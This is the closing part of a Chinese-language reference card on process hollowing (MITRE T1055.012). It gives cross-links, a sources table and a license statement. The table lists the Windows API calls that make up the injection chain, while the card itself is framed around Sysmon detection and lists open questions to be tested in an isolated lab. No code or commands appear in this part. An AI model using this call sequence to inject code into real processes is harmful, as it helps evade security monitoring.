- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：4688、Sysmon 1/8/10/25 分工与配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)：T1055.012 的 Atomic Red Team 静态对照。
- [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：Event ID 25 ProcessTampering 说明与事件编号表。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题与发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| Microsoft Learn | CreateProcessW（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> | 文档页 2026-12-22 核对 | `CREATE_SUSPENDED` 语义、主线程挂起与 `PROCESS_INFORMATION` 句柄 |
| Microsoft Learn | ZwQueryInformationProcess / PROCESS_BASIC_INFORMATION（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-zwqueryinformationprocess> | WDK 文档，2026-12-22 核对 | `ProcessBasicInformation=0`、PBI 布局、`STATUS_INFO_LENGTH_MISMATCH` `0xC0000004` |
| Microsoft Learn | ZwUnmapViewOfSection（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwunmapviewofsection> | WDK 文档，2026-12-22 核对 | 解除进程地址空间中的映像视图与权限失败分支 |
| Microsoft Learn | VirtualAllocEx / WriteProcessMemory / VirtualProtectEx / FlushInstructionCache（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> | 文档页 2026-12-22 核对 | 远程分配基址与 `MEM_COMMIT|MEM_RESERVE`、`PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE` 权限、保护常量 |
| Microsoft Learn | GetThreadContext / SetThreadContext / ResumeThread（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setthreadcontext> | 文档页 2026-12-22 核对 | x64 `CONTEXT` 与 `CONTEXT_FULL`、`ResumeThread` 返回旧挂起计数 |
| Microsoft Learn | Sysmon events / Sysmon（Microsoft Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（2026-12-15 页面版本） | 事件 1/8/10/25 语义、Schema 与 `<ProcessTampering>` 过滤 |
| MITRE ATT&CK | Process Injection: Process Hollowing（MITRE） | <https://attack.mitre.org/techniques/T1055/012/> | 页面版本 2.0（2026-12-22 核对） | `T1055.012` 定义、战术与检测/缓解方向 |
| Sysmon Community Guide | Process Tampering（TrustedSec） | <https://github.com/trustedsec/SysmonCommunityGuide/blob/master/chapters/process-tampering.md> | 2026-12-22 核对 | 事件 25 字段（`ProcessGuid`、`ProcessId`、`Image`、`Type`）与误报来源 |

未在官方文档中取得稳定结论或未在本机实测的事项：`NtUnmapViewOfSection` 在挂起子进程上的全部失败码分布、不同 Windows 版本挂起主线程初始 `Rip` 与 `Rcx` 语义及加载器重算入口的时机、`CONTEXT.Rcx` 写入后能否在所有版本稳定进入载荷入口、Sysmon 25 在本卡调用链上的实际触发类型与字段枚举、ACG/CET 策略下的实际拦截表现、事件 10 的实际 `GrantedAccess` 值与 `CallTrace` 表现，均留待隔离靶场回填；本卡证据状态为「文档核对」，不写成靶场实测。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、基址、PID 与日志时间戳均为虚构。

取得日期：2026-12-22。
